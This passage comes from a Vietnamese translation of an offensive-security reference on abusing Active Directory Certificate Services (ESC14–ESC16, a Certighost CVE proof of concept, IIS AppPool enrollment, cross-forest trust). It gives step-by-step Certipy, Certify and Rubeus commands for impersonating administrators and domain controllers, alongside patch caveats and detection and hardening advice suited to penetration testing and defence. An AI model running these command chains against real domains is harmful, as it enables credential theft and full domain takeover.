- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (ánh xạ theo hàm băm SHA1 của khóa công khai thô của chứng chỉ - nhìn chung là mạnh)

Mức độ an toàn của các ánh xạ này phụ thuộc vào các mã định danh trong ánh xạ. Microsoft phân loại các ánh xạ dựa trên email hoặc tên Subject, bao gồm `X509:<RFC822>`, là **yếu**. Ở chế độ Full Enforcement, chứng chỉ không có ánh xạ mạnh sẽ bị từ chối; bản cập nhật bảo mật Windows tháng 9 năm 2025 đã loại bỏ tùy chọn quay lại chế độ Compatibility. Vì vậy, chỉ riêng một ánh xạ yếu không còn là con đường mạo danh đáng tin cậy trong điều kiện hiện nay. Hãy kiểm tra mức bản vá thực tế của domain controller và cách hệ thống xử lý ánh xạ chứng chỉ trước khi đánh giá một tình huống ánh xạ yếu. Quyền ghi vào `altSecurityIdentities` là một đầu mối riêng: kẻ tấn công có chứng chỉ đáng tin cậy phù hợp có thể thêm một ánh xạ tường minh **mạnh**, tùy thuộc vào các quyền có hiệu lực và quá trình xác thực chứng chỉ. Xem [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) và [nghiên cứu về ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Các trường hợp xác thực bằng chứng chỉ thất bại cũng cần được chẩn đoán: tài khoản đích bị vô hiệu hóa hoặc mật khẩu hết hạn có thể ngăn đăng nhập ngay cả khi bản thân chứng chỉ vẫn còn hiệu lực.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Kịch bản lạm dụng

ESC14 nhắm vào **các ánh xạ chứng chỉ tường minh** trong Active Directory (AD), cụ thể là thuộc tính `altSecurityIdentities`. Nếu thuộc tính này được thiết lập (theo thiết kế hoặc do cấu hình sai), kẻ tấn công có thể mạo danh tài khoản bằng cách xuất trình chứng chỉ khớp với ánh xạ.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Kịch bản A: Kẻ tấn công có thể ghi vào `altSecurityIdentities`

 **Điều kiện tiên quyết**: Kẻ tấn công có quyền ghi vào thuộc tính `altSecurityIdentities` của tài khoản đích hoặc có quyền tự cấp quyền đó thông qua một trong các quyền sau trên đối tượng AD đích:  
- Quyền ghi thuộc tính `altSecurityIdentities`  
- Quyền ghi thuộc tính `Public-Information`  
- Quyền ghi thuộc tính (tất cả)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Chủ sở hữu*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Kịch bản B: Tài khoản đích có ánh xạ yếu qua X509RFC822 (Email)

- **Điều kiện tiên quyết mang tính lịch sử hoặc có điều kiện**: Tài khoản đích có ánh xạ X509RFC822 yếu trong `altSecurityIdentities`, kẻ tấn công có thể chỉnh sửa thuộc tính `mail` của một người đăng ký chứng chỉ, và một template phù hợp đưa email đó vào chứng chỉ xác thực máy khách mà không có ràng buộc SID xung đột. Việc xác thực cũng đòi hỏi môi trường vẫn chấp nhận ánh xạ yếu; Full Enforcement từ chối các ánh xạ chứng chỉ chỉ có ánh xạ yếu. Chỉ riêng thuộc tính `mail` có thể ghi được mới là một đầu mối.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Kịch bản C: Tài khoản đích có ánh xạ X509IssuerSubject

- **Điều kiện tiên quyết**: Tài khoản đích có ánh xạ tường minh X509IssuerSubject yếu trong `altSecurityIdentities`. Kẻ tấn công có thể đặt thuộc tính `cn` hoặc `dNSHostName` trên một principal nạn nhân sao cho khớp với Subject trong ánh xạ X509IssuerSubject của tài khoản đích. Sau đó, kẻ tấn công có thể đăng ký chứng chỉ với tư cách nạn nhân và dùng chứng chỉ này để xác thực với tư cách tài khoản đích.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Kịch bản D: Tài khoản đích có ánh xạ X509SubjectOnly

- **Điều kiện tiên quyết**: Tài khoản đích có ánh xạ tường minh X509SubjectOnly yếu trong `altSecurityIdentities`. Kẻ tấn công có thể đặt thuộc tính `cn` hoặc `dNSHostName` trên một principal nạn nhân sao cho khớp với Subject trong ánh xạ X509SubjectOnly của tài khoản đích. Sau đó, kẻ tấn công có thể đăng ký chứng chỉ với tư cách nạn nhân và dùng chứng chỉ này để xác thực với tư cách tài khoản đích.
### <span class="translation-source-anchor" id="concrete-operations"></span>Các thao tác cụ thể
#### <span class="translation-source-anchor" id="scenario-a"></span>Kịch bản A

Yêu cầu một chứng chỉ từ certificate template `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Lưu và chuyển đổi chứng chỉ

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 Xác thực (bằng chứng chỉ)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Dọn dẹp (tùy chọn)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Để biết các phương pháp tấn công cụ thể hơn trong nhiều tình huống tấn công khác nhau, vui lòng tham khảo: [kỹ thuật khai thác adcs-esc14](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>Chính sách ứng dụng EKUwu (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Giải thích

[Nghiên cứu gốc về ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) giải thích cách các chính sách ứng dụng được cung cấp trong yêu cầu sử dụng mẫu V1 có thể ghi đè Extended Key Usage đã cấu hình trên một **CA cấp chứng chỉ chưa được vá**.<sup>[[15]](#references)</sup> Một mẫu có khả năng bị khai thác cũng phải được công bố, cho phép đăng ký, cho phép các thuộc tính cần thiết của chủ thể và yêu cầu, đồng thời không có bước phê duyệt hoặc yêu cầu chữ ký nào cản trở. Chỉ có quyền đăng ký không đủ để chứng minh có thể khai thác. Việc sử dụng Certificate Request Agent còn có thể phụ thuộc vào một mẫu thứ hai phù hợp và các hạn chế đối với enrollment agent; hãy xác nhận trạng thái vá của CA và kết quả cấp chứng chỉ trước khi khẳng định có thể khai thác theo cách đó.

### <span class="translation-source-anchor" id="abuse-7"></span>Khai thác

[Tài liệu về leo thang đặc quyền của Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc15-arbitrary-application-policy-injection-in-v1-templates-cve-2024-49019-ekuwu) có các ví dụ sử dụng chi tiết hơn.<sup>[[14]](#references)</sup>


Lệnh `find` của Certipy có thể giúp xác định các mẫu V1 có khả năng bị ảnh hưởng bởi ESC15 nếu CA chưa được vá.

```bash
certipy find -username cccc@aaa.htb -password aaaaaa -dc-ip 10.0.0.100
```

#### <span class="translation-source-anchor" id="scenario-a-direct-impersonation-via-schannel"></span>Kịch bản A: Mạo danh trực tiếp thông qua Schannel

**Bước 1: Yêu cầu chứng chỉ, đưa Application Policy "Client Authentication" và UPN của mục tiêu vào yêu cầu.** Kẻ tấn công `attacker@corp.local` nhắm mục tiêu `administrator@corp.local` bằng mẫu V1 "WebServer" (cho phép người đăng ký tự cung cấp subject).

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -upn 'administrator@corp.local' -sid 'S-1-5-21-...-500' \
    -application-policies 'Client Authentication'
```

- `-template 'WebServer'`: Mẫu V1 dễ bị tấn công với tùy chọn "Enrollee supplies subject".
- `-application-policies 'Client Authentication'`: Chèn OID `1.3.6.1.5.5.7.3.2` vào phần mở rộng Application Policies của CSR.
- `-upn 'administrator@corp.local'`: Đặt UPN trong SAN để mạo danh.

**Bước 2: Xác thực qua Schannel (LDAPS) bằng chứng chỉ đã lấy được.**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100' -ldap-shell
```

#### <span class="translation-source-anchor" id="scenario-b-pkinitkerberos-impersonation-via-enrollment-agent-abuse"></span>Kịch bản B: Mạo danh PKINIT/Kerberos thông qua việc lạm dụng Enrollment Agent

**Bước 1: Yêu cầu một chứng chỉ từ mẫu V1 (có tùy chọn "Enrollee supplies subject"), đồng thời chèn Application Policy "Certificate Request Agent".** Chứng chỉ này dành cho kẻ tấn công (`attacker@corp.local`) để trở thành enrollment agent. Ở đây không chỉ định UPN cho danh tính của chính kẻ tấn công, vì mục tiêu là có được khả năng của enrollment agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: Chèn OID `1.3.6.1.4.1.311.20.2.1`.

**Bước 2: Sử dụng chứng chỉ "agent" để yêu cầu cấp chứng chỉ thay mặt cho một người dùng đích có đặc quyền.** Đây là một bước tương tự ESC3, sử dụng chứng chỉ từ Bước 1 làm chứng chỉ agent.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Bước 3: Xác thực với tư cách người dùng có đặc quyền bằng chứng chỉ "on-behalf-of".**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Phần mở rộng bảo mật bị vô hiệu hóa trên CA (trên toàn hệ thống)-ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Giải thích

**ESC16 (Leo thang đặc quyền do thiếu phần mở rộng szOID_NTDS_CA_SECURITY_EXT)** mô tả việc phần mở rộng SID **szOID_NTDS_CA_SECURITY_EXT** bị vô hiệu hóa trên toàn CA. Đây là dấu hiệu về cấu hình, không phải bằng chứng cho thấy một chứng chỉ có thể xác thực dưới danh nghĩa tài khoản khác. Việc mạo danh còn đòi hỏi quyền kiểm soát các thuộc tính hoặc ánh xạ của tài khoản liên quan, một mẫu chứng chỉ xác thực máy khách cho phép đăng ký, và một cơ chế ánh xạ chứng chỉ được bộ điều khiển miền hoặc dịch vụ thực tế chấp nhận. KDC đã được vá ở chế độ Full Enforcement sẽ từ chối chứng chỉ không có phần mở rộng SID, trừ khi chứng chỉ đó có một ánh xạ mạnh khác; quy trình Kerberos chỉ dùng UPN dưới đây áp dụng cho các KDC cũ hơn hoặc đang ở chế độ tương thích vẫn chấp nhận ánh xạ yếu. Xem [hướng dẫn của Microsoft về ánh xạ chứng chỉ và chế độ thực thi](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Bạn cũng có thể tham khảo bài viết này để tìm hiểu thêm về nguyên lý chi tiết:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Khai thác

Ví dụ Kerberos chỉ dùng UPN mang tính lịch sử sau đây dựa trên [tài liệu ESC16 của Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Ví dụ này yêu cầu một KDC vẫn chấp nhận ánh xạ yếu tạo ra từ quy trình đó; `StrongCertificateBindingEnforcement=1` không còn là một tùy chọn ghi đè được hỗ trợ sau bản cập nhật bảo mật Windows ngày 9 tháng 9 năm 2025.<sup>[[14]](#references)</sup>

Để xác định liệu môi trường Active Directory Certificate Services (AD CS) có dễ bị tấn công qua **ESC16** hay không

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Bước 1: Đọc UPN ban đầu của tài khoản nạn nhân (Tùy chọn - để khôi phục).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Bước 2: Cập nhật UPN của tài khoản nạn nhân thành `sAMAccountName` của quản trị viên mục tiêu.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Bước 3: (Nếu cần) Lấy thông tin xác thực của tài khoản "nạn nhân" (ví dụ: thông qua Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Bước 4: Yêu cầu cấp chứng chỉ với tư cách người dùng "victim" từ một template xác thực máy khách mà tài khoản có quyền đăng ký (ví dụ: "User") trên CA được cấu hình theo ESC16.** CA bỏ qua phần mở rộng bảo mật SID trong chứng chỉ được cấp, nhưng chỉ riêng điều này chưa tạo ra một ánh xạ xác thực có thể sử dụng. Thiết lập biến môi trường cho bộ nhớ đệm thông tin xác thực Kerberos (lệnh shell):

```bash
export KRB5CCNAME=victim.ccache
```

Sau đó yêu cầu chứng chỉ:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Bước 5: Khôi phục UPN của tài khoản "nạn nhân".**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Bước 6: Trên một KDC cũ hoặc đang ở chế độ tương thích chấp nhận kiểu ánh xạ yếu này, hãy xác thực với tư cách quản trị viên mục tiêu.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Thay thế danh tính qua callback truy vấn tiếp LDAP/LSA giả mạo (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Giải thích

**Certighost** khai thác **đường dẫn truy vấn tiếp / callback khi đăng ký chứng chỉ của AD CS**, trong đó CA tin tưởng các thuộc tính yêu cầu do bên gửi cung cấp để xác định danh tính cần đưa vào chứng chỉ được cấp. Trong PoC công khai, yêu cầu được tạo có chứa:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: host/IP do kẻ tấn công kiểm soát mà CA sẽ liên hệ
- **`rmd`**: **tên DNS của Domain Controller mục tiêu** cần mạo danh

Nếu CA thực hiện truy vấn tiếp đó, CA sẽ kết nối đến kẻ tấn công qua **SMB/LSA (`445`)** và **LDAP (`389`)**. Kẻ tấn công sử dụng một **tài khoản máy tính có thật** (thường được tạo thông qua **`ms-DS-MachineAccountQuota`** mặc định) để phiên callback xác thực dưới danh nghĩa một principal hợp lệ trong domain, nhưng các dịch vụ giả mạo lại trả về những thuộc tính danh tính của **DC mục tiêu**:

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Nếu CA **không ràng buộc bằng mật mã danh tính được trả về với principal đã xác thực trong phiên callback**, CA có thể cấp chứng chỉ cho **Domain Controller** dù phiên đó đã xác thực bằng tài khoản máy tính do kẻ tấn công kiểm soát. Về mặt cơ chế, lỗi này khác với **Certifried**: thay vì ghi lại các thuộc tính AD như `dNSHostName`, kẻ tấn công **thay thế dữ liệu danh tính trong quá trình CA phân giải danh tính qua callback**.<sup>[[2]](#references)</sup>

**Các điều kiện tiên quyết hữu ích:**

- **Thông tin xác thực domain** có đặc quyền thấp
- Khả năng **tạo hoặc tái sử dụng một tài khoản máy tính**
- **CA** có thể kết nối qua mạng đến các **cổng `389` và `445`** do kẻ tấn công kiểm soát
- Đường dẫn xử lý yêu cầu của CA dễ bị tấn công / chưa được vá (bản cập nhật Microsoft ngày **14 tháng 7 năm 2026** đã bổ sung **xác thực DC cho `cdc`** cùng với **bước so sánh SID đã phân giải**)

Sau đó, **`.pfx`** thu được có thể được dùng cho **PKINIT**, tạo ra một **`.ccache`** và, trong quy trình PoC đã công bố, **NT hash của DC mục tiêu**; thông thường, như vậy là đủ để **chiếm quyền kiểm soát toàn bộ domain**.

### <span class="translation-source-anchor" id="abuse-9"></span>Khai thác

PoC công khai tự động hóa toàn bộ chuỗi thao tác:<sup>[[1]](#references)</sup>

1. Tạo hoặc tái sử dụng một **tài khoản máy tính** do kẻ tấn công kiểm soát.
2. Khởi chạy **các dịch vụ lắng nghe LDAP và SMB/LSA giả mạo** trên `389` và `445`.
3. Gửi yêu cầu cấp chứng chỉ chứa các thuộc tính **`cdc`** do kẻ tấn công kiểm soát và **`rmd`** của mục tiêu.
4. Để CA xác thực với các dịch vụ lắng nghe giả mạo dưới danh nghĩa tài khoản máy tính do kẻ tấn công kiểm soát, nhưng trả lời các truy vấn danh tính bằng thuộc tính của **DC mục tiêu**.
5. Nhận **chứng chỉ DC** do CA ký, rồi dùng chứng chỉ đó cho **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Các tùy chọn khi chạy hữu ích từ PoC:

- `--listener <ip>`: chỉ định rõ IP callback được công bố trong `cdc`
- `--computer-name <NAME$>`: sử dụng lại một tài khoản máy hiện có thay vì tạo tài khoản mới

**Lưu ý khi vận hành:**

- PoC cần quyền **root** vì nó lắng nghe trên các **cổng đặc quyền** `389` và `445`.
- Khai thác thành công sẽ ghi **`.pfx` của DC** và **`.ccache` Kerberos** vào máy cục bộ.
- Vì chứng chỉ ánh xạ tới một **tài khoản Domain Controller**, các bước tiếp theo có thể bao gồm **xác thực Kerberos bằng chứng chỉ**, **DCSync** và sử dụng lại **machine NT hash** đã thu hồi.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Dùng quyền đăng ký chứng chỉ máy của IIS AppPool để có quyền Administrator trên cùng máy chủ

Một IIS pool chạy dưới danh tính `ApplicationPoolIdentity` sử dụng **tài khoản máy tính** của máy chủ để truy cập tài nguyên mạng từ máy chủ đó. Vì vậy, việc thực thi mã dưới danh tính `IIS AppPool\<POOL>` vẫn có đặc quyền thấp trong token cục bộ, nhưng có thể gửi yêu cầu AD CS mà CA xác thực dưới danh tính `HOST$`; đây là sự chuyển đổi danh tính khi truy cập ra ngoài, không phải mạo danh token hay leo thang đặc quyền cục bộ kiểu Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Chuỗi này đòi hỏi một máy chủ IIS đã tham gia domain, một Enterprise CA có thể truy cập qua RPC, một template xác thực máy đã được công bố mà máy tính có quyền đăng ký chứng chỉ, hỗ trợ PKINIT, và khả năng kết nối tới KDC/SMB. Danh tính pool tùy chỉnh sẽ thay đổi principal dùng khi truy cập ra ngoài, vì vậy hãy xác nhận pool thực sự sử dụng `ApplicationPoolIdentity` trước khi giả định danh tính đó là `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Đăng ký chứng chỉ bằng khóa do kẻ tấn công kiểm soát

Tạo cặp khóa và CSR ở nơi khác, không phải trên máy chủ IIS, và giữ lại khóa riêng. Chỉ gửi **CSR** từ worker đã bị xâm nhập. [Certi-Bhai ASPX PoC](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) tạo một phiên bản `CertificateAuthority.Request`, đặt `CertificateTemplate:Machine`, gọi `ICertRequest::Submit` và trả về chứng chỉ đã được cấp. Sử dụng chuỗi cấu hình CA `CAHOST\CA-NAME`; một template `Machine` thông thường sẽ tạo subject từ AD, nên không cần dữ liệu subject/SAN do bên yêu cầu cung cấp.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Ghép chứng chỉ được trả về với **khóa tương ứng đã giữ lại**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` chỉ hoạt động khi Windows đã có thể liên kết chứng chỉ với một khóa riêng có thể truy cập; đối với các tệp PEM riêng biệt, hãy tạo PKCS#12 một cách tường minh:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Sử dụng PFX cho PKINIT và giữ TGT của máy tính được trả về ở dạng base64 thay vì đưa ngay vào phiên làm việc:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self kết hợp với việc thay thế dịch vụ trên cùng một máy chủ

S4U2Self cho phép một dịch vụ lấy ticket **cho chính nó** có chứa dữ liệu phân quyền của người dùng khác. Với TGT của tài khoản máy tính, Rubeus có thể yêu cầu ticket đó cho một người dùng có đặc quyền, sửa tên dịch vụ trong KRB-CRED được trả về thành CIFS, rồi nạp ticket đó. Đây là kỹ thuật cục bộ “ủy quyền cho chính mình”: kỹ thuật này không yêu cầu S4U2Proxy hoặc một mục `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

Ticket được thay thế chỉ có thể dùng cho các dịch vụ trên **cùng một tài khoản máy tính/khóa** (ở đây là CIFS trên `HOST`). Đây không phải là ticket Administrator có thể tái sử dụng cho các máy khác trong domain. Ngoài ra, kết quả được minh họa là quyền truy cập SMB/hệ thống tệp với đặc quyền Administrator; để có được một tiến trình `NT AUTHORITY\SYSTEM` cục bộ, vẫn cần một bước thực thi từ xa riêng biệt.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Phát hiện và tăng cường bảo mật

- Trên CA, đối chiếu các sự kiện của Certification Services **4886** (đã nhận yêu cầu) và **4887** (đã cấp) để phát hiện các yêu cầu bất thường đối với template `Machine` từ tài khoản máy chủ IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- Trên các DC, sự kiện **4768** bao gồm các trường chứng chỉ khi sử dụng xác thực trước bằng chứng chỉ; hãy cảnh báo về các yêu cầu PKINIT TGT bất thường từ tài khoản máy chủ web. Tiếp đó, theo dõi các yêu cầu **4769** liên quan đến danh tính đặc quyền bị mạo danh và cùng một máy chủ. Vì Rubeus `/altservice` ghi lại tên dịch vụ KRB-CRED ở phía máy khách, không nên yêu cầu tên dịch vụ trong sự kiện 4769 ở phía DC phải là `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Tìm kiếm hoạt động `w3wp.exe` truy cập các endpoint RPC của CA, việc tạo tệp ASPX ngoài dự kiến, truy cập đã xác thực bằng Kerberos vào các share quản trị và hoạt động trích xuất bí mật. Khi có thể, hãy hạn chế quyền truy cập từ tầng ứng dụng đến CA RPC/KDC/SMB, đồng thời loại bỏ quyền đăng ký chứng chỉ của máy tính hoặc các template xác thực máy không cần thiết cho hoạt động vận hành.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Giải thích việc xâm phạm các forest bằng chứng chỉ dưới dạng bị động

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Các mối quan hệ tin cậy giữa forest bị phá vỡ bởi CA đã bị xâm phạm

Việc cấu hình **đăng ký chứng chỉ xuyên forest** được thực hiện tương đối đơn giản. **Chứng chỉ CA gốc** từ forest tài nguyên được quản trị viên **công bố cho các forest tài khoản**, và các chứng chỉ **CA doanh nghiệp** từ forest tài nguyên được **thêm vào `NTAuthCertificates` và các container AIA trong từng forest tài khoản**. Nói rõ hơn, cách bố trí này trao cho **CA trong forest tài nguyên toàn quyền kiểm soát** tất cả các forest khác mà CA đó quản lý PKI. Nếu CA này **bị kẻ tấn công xâm phạm**, chứng chỉ cho mọi người dùng trong cả forest tài nguyên lẫn các forest tài khoản đều có thể **bị chúng giả mạo**, qua đó phá vỡ ranh giới bảo mật của forest.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Quyền đăng ký chứng chỉ được cấp cho các principal bên ngoài

Trong môi trường nhiều forest, cần thận trọng với các Enterprise CA **công bố các template chứng chỉ** cho phép **Authenticated Users hoặc các principal bên ngoài** (người dùng/nhóm không thuộc forest chứa Enterprise CA) có **quyền đăng ký chứng chỉ và chỉnh sửa**.\
Khi người dùng xác thực thông qua một mối quan hệ tin cậy, **SID của Authenticated Users** được AD thêm vào token của người dùng đó. Vì vậy, nếu một domain có Enterprise CA với template **cho phép Authenticated Users đăng ký chứng chỉ**, người dùng từ một forest khác có thể **đăng ký chứng chỉ theo template đó**. Tương tự, nếu **một template cấp quyền đăng ký chứng chỉ một cách tường minh cho principal bên ngoài**, thì **một mối quan hệ kiểm soát truy cập xuyên forest được tạo ra**, cho phép principal từ một forest **đăng ký chứng chỉ theo template của forest khác**.

Cả hai trường hợp đều dẫn đến **việc mở rộng bề mặt tấn công** từ forest này sang forest khác. Kẻ tấn công có thể khai thác các thiết lập của template chứng chỉ để có thêm đặc quyền trong một domain bên ngoài.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Kho lưu trữ PoC CVE-2026-54121 của aniqfakhrul](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [H0j3n - Phân tích kỹ thuật về Certighost](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0 – Blog SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Certified Pre-Owned: Lạm dụng Active Directory Certificate Services](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, giao diện đồ họa BloodHound, các phương thức xác thực và yêu cầu mới cùng nhiều nội dung khác](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Shadow Credentials: Lạm dụng ánh xạ tài khoản Key Trust để chiếm quyền tài khoản](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Câu chuyện về việc (lạm) dụng Enhanced Key](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – Chuyển tiếp yêu cầu đến AD Certificate Services qua RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: Truy cập shell vào ADCS CA bằng YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – Kỹ thuật lạm dụng ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – Kỹ thuật lạm dụng ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Wiki Certipy – Leo thang đặc quyền (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: Không chỉ là một kỹ thuật ESC khác của AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: Cấu hình sai và khai thác](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – Xem xét lại “Delegate 2 Thyself”](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – PoC đăng ký chứng chỉ AD CS qua IIS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – Leo thang đặc quyền từ IIS AppPool qua endpoint RPC của AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – Danh tính Application Pool](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Đặc tả mở của Microsoft – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – Lệnh pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Kiểm tra hoạt động của Certification Services](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Sự kiện 4768: Một ticket xác thực Kerberos đã được yêu cầu](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
